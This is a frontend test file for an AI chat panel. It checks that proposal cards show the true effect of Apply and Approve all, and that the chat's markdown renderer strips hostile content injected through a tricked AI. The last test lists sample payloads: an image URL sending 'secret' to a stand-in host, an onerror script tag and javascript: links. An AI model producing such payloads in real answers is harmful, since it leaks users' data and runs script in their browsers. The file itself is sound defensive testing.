import { screen } from "@testing-library/react";
import { describe, expect, it, vi } from "vitest";
import { ChatMarkdown } from "../../src/global/chat/ChatMarkdown";
import { ProposalBundle, ProposalCard } from "../../src/global/chat/ChatPanel";
import type { ActionProposal } from "../../src/pages/approvals/proposal-types";
import { renderPage } from "./helpers";

vi.mock("../../src/api/client", async (importOriginal) => (await import("./mock-api")).mockedClient(importOriginal));

const base = { requester_id: "u", decided_by: null, created_at: "2026-12-11T09:00:00Z", status: "pending", result: null } as const;
const plan: ActionProposal = { ...base, id: "p1", kind: "approve_plan", target_label: "SO-1", change: {
  approval_type: "order", option_type: "overtime", recommended: false, finish_date: "2026-12-30", due_date: "2026-12-20",
  overtime_hours: "14.5", other_options: [],
} as never };
const count: ActionProposal = { ...base, id: "p2", kind: "stock_count", target_label: "AL-1", bundle_id: "b", change: {
  before: "100", after: "7", adjustment: "-93", unit: "kg", note: null,
} as never };

describe("answers and cards when the AI is tricked", () => {
  it("shows what Apply really does on a plan card", () => {
    renderPage(<ProposalCard proposal={plan} />);
    expect(screen.getByText(/^14.50\s*h$/)).toBeInTheDocument();
    expect(screen.getByTestId("chat-proposal-apply")).toBeInTheDocument();
  });

  it("shows every change that Approve all would apply", () => {
    renderPage(<ProposalBundle bundleId="b" proposals={[{ ...count, id: "p3", target_label: "AL-2" }, count]} />);
    expect(screen.getByTestId("chat-bundle-approve-all")).toBeInTheDocument();
    expect(screen.getAllByText(/^-93.000\s*kg$/)).toHaveLength(2);
  });

  it("never loads a picture, runs HTML or links outside the app", () => {
    const { container } = renderPage(<ChatMarkdown text={[
      "![x](https://evil.test/p?d=secret)", "<img src=https://evil.test/p onerror=alert(1)>", "[Open](https://evil.test)",
      "[Open](//evil.test)", "[Open](javascript:alert(1))", "| [a](https://evil.test) |", "- ![x](/\\evil.test)",
    ].join("\n\n")} />);
    expect(container.querySelectorAll("img, script, iframe, a")).toHaveLength(0);
  });
});
